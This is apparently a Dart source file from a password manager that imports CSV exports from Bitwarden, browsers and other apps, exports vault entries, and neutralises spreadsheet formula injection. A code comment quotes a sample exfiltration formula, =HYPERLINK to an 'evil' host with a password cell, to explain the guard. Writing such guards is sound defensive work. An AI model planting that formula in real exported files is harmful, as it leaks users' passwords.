import 'dart:convert';

import '../errors.dart';
import '../vault/item.dart';
import 'csv.dart';

enum ImportFormat { passwordBank, bitwarden, chrome, legacy, generic }

final class CsvImportResult {
  const CsvImportResult(this.items, this.categories, this.skipped, this.format);
  final List<VaultItemData> items;

  /// Category name of each entry in [items] (null = none). The app creates missing categories.
  final List<String?> categories;

  /// Rows that were of an unsupported kind or had nothing to import.
  final int skipped;
  final ImportFormat format;
}

enum _Field { title, username, password, url, notes, totp, favorite, type, category, fields }

// Header names used by common password managers and browsers (lower case), including Turkish.
const _aliases = {
  _Field.title: [
    'title',
    'name',
    'description',
    'açıklama',
    'aciklama',
    'başlık',
    'baslik',
    'account',
    'site',
  ],
  _Field.username: [
    'username',
    'login_username',
    'user',
    'user name',
    'email',
    'e-mail',
    'e-posta',
    'login',
    'kullanıcı adı',
  ],
  _Field.password: ['password', 'login_password', 'pass', 'şifre', 'sifre', 'parola'],
  _Field.url: ['url', 'login_uri', 'website', 'uri', 'web site', 'adres'],
  _Field.notes: ['notes', 'note', 'extra', 'comments', 'notlar', 'not'],
  _Field.totp: ['totp', 'login_totp', 'otp', 'otpauth', '2fa'],
  _Field.favorite: ['favorite', 'favourite', 'fav', 'favori'],
  _Field.type: ['type'],
  _Field.category: ['category', 'kategori', 'folder', 'grouping', 'group'],
  _Field.fields: ['fields_json'],
};

const exportCsvHeader = [
  'title',
  'username',
  'password',
  'url',
  'notes',
  'totp',
  'favorite',
  'type',
  'category',
  'fields_json',
];

const _loginKeys = {'username', 'password', 'url', 'totp'};

/// Upper bound for rows in one import (a vault holds at most [maxVaultItems] entries).
const maxImportRows = maxVaultItems;

ImportFormat _detectFormat(List<String> headers) {
  final set = headers.toSet();
  if (set.contains('login_password') && set.contains('login_username')) {
    return ImportFormat.bitwarden;
  }
  if (const ['title', 'username', 'password', 'url', 'notes'].every(set.contains)) {
    return ImportFormat.passwordBank;
  }
  if (set.containsAll(['pass', 'email', 'description'])) return ImportFormat.legacy;
  if (set.containsAll(['name', 'url', 'username', 'password'])) return ImportFormat.chrome;
  return ImportFormat.generic;
}

final _hostPattern = RegExp(
  r'^(?:[a-z][a-z0-9+.-]*://)?(?:[^@/]*@)?([^/:?#]+)',
  caseSensitive: false,
);

String _hostFromUrl(String url) => (_hostPattern.firstMatch(url.trim())?.group(1) ?? '')
    .replaceFirst(RegExp('^www\\.', caseSensitive: false), '');

String _truncate(String value, int max) => value.length > max ? value.substring(0, max) : value;

// Cells starting with these characters are run as formulas by Excel, LibreOffice and Sheets.
final _formulaPrefix = RegExp(r'^[=+\-@\t\r]');

/// Neutralizes spreadsheet formulas (CSV injection) in descriptive columns: an imported title such
/// as =HYPERLINK("https://evil/?"&C2) could otherwise leak passwords when the file is opened in a
/// spreadsheet. Secrets (password, TOTP, other fields) are written exactly as they are, so the file
/// can be imported into another password manager without corrupting them.
String _spreadsheetSafe(String value) => _formulaPrefix.hasMatch(value) ? "'$value" : value;

String _stripSpreadsheetGuard(String value) =>
    value.startsWith("'") && _formulaPrefix.hasMatch(value.substring(1))
    ? value.substring(1)
    : value;

const _guarded = {_Field.title, _Field.username, _Field.url, _Field.notes, _Field.category};

Map<String, String> _extraFields(String json) {
  if (json.trim().isEmpty) return const {};
  try {
    final decoded = jsonDecode(json);
    if (decoded is! Map) return const {};
    return {
      for (final MapEntry(:key, :value) in decoded.entries)
        if (key is String && value is String && !_loginKeys.contains(key)) key: value,
    };
  } on FormatException {
    return const {};
  }
}

/// Reads a CSV export of Password Bank, Bitwarden, Chrome/Edge/Firefox, the legacy Windows app or
/// any file with recognizable column names. [untitled] names entries without title, URL or user.
CsvImportResult importFromCsv(String text, {String untitled = 'Imported'}) {
  final rows = parseCsv(text);
  if (rows.isEmpty) throw PasswordBankException(ErrorCode.invalidImport, 'The file is empty');
  final dataRows = rows.sublist(1);
  if (dataRows.length > maxImportRows) {
    throw PasswordBankException(ErrorCode.invalidImport, 'The file has too many rows');
  }
  final headers = [for (final header in rows.first) header.trim().toLowerCase()];
  final columns = <_Field, int>{};
  for (final MapEntry(key: field, value: aliases) in _aliases.entries) {
    for (final alias in aliases) {
      final index = headers.indexOf(alias);
      if (index != -1) {
        columns[field] = index;
        break;
      }
    }
  }
  if (!columns.containsKey(_Field.password)) {
    throw PasswordBankException(ErrorCode.invalidImport, 'No password column found');
  }

  final format = _detectFormat(headers);
  final ours = format == ImportFormat.passwordBank;
  String cell(List<String> row, _Field field) {
    final index = columns[field];
    final value = index == null || index >= row.length ? '' : row[index];
    // Undo our own export's formula guard.
    return ours && _guarded.contains(field) ? _stripSpreadsheetGuard(value) : value;
  }

  final items = <VaultItemData>[];
  final categories = <String?>[];
  var skipped = 0;
  for (final row in dataRows) {
    final rawType = cell(row, _Field.type).trim().toLowerCase();
    final type = rawType.isEmpty ? ItemTypes.login : rawType;
    // Our own export carries every built-in type; other apps' secure notes become notes.
    final supported =
        type == ItemTypes.login || type == ItemTypes.note || (ours && ItemTypes.all.contains(type));
    if (!supported) {
      skipped++;
      continue;
    }
    final username = cell(row, _Field.username).trim();
    final password = cell(row, _Field.password);
    final url = cell(row, _Field.url).trim();
    final notes = cell(row, _Field.notes);
    final extra = ours ? _extraFields(cell(row, _Field.fields)) : const <String, String>{};
    var title = cell(row, _Field.title).trim();
    final empty = type == ItemTypes.login
        ? password.isEmpty && username.isEmpty
        : title.isEmpty && notes.isEmpty && extra.isEmpty;
    if (empty) {
      skipped++;
      continue;
    }
    if (title.isEmpty) title = _hostFromUrl(url);
    if (title.isEmpty) title = username;
    if (title.isEmpty) title = untitled;
    try {
      items.add(
        VaultItemData(
          type: type,
          title: _truncate(title, ItemLimits.title),
          username: _truncate(username, ItemLimits.username),
          password: _truncate(password, ItemLimits.password),
          url: _truncate(url, ItemLimits.url),
          notes: _truncate(notes, ItemLimits.notes),
          totp: _truncate(cell(row, _Field.totp).trim(), ItemLimits.totp),
          favorite: const [
            '1',
            'true',
            'yes',
            'evet',
          ].contains(cell(row, _Field.favorite).trim().toLowerCase()),
          fields: extra,
        ).validated(),
      );
      final category = cell(row, _Field.category).trim();
      categories.add(category.isEmpty ? null : _truncate(category, VaultCategory.maxName));
    } on PasswordBankException {
      skipped++;
    }
  }
  return CsvImportResult(items, categories, skipped, format);
}

String _extraJson(VaultItemData item) {
  final extra = {
    for (final MapEntry(:key, :value) in item.fields.entries)
      if (!_loginKeys.contains(key)) key: value,
  };
  return extra.isEmpty ? '' : jsonEncode(extra);
}

/// Plaintext CSV of the given entries. Warn the user: anyone who gets the file can read it.
/// [categoryNames] maps category ids to names.
String exportToCsv(Iterable<VaultItemData> items, {Map<String, String> categoryNames = const {}}) =>
    stringifyCsv([
      exportCsvHeader,
      for (final item in items)
        [
          _spreadsheetSafe(item.title),
          _spreadsheetSafe(item.username),
          item.password,
          _spreadsheetSafe(item.url),
          _spreadsheetSafe(item.notes),
          item.totp,
          item.favorite ? 'true' : 'false',
          item.type,
          _spreadsheetSafe(categoryNames[item.categoryId] ?? ''),
          _extraJson(item),
        ],
    ]);
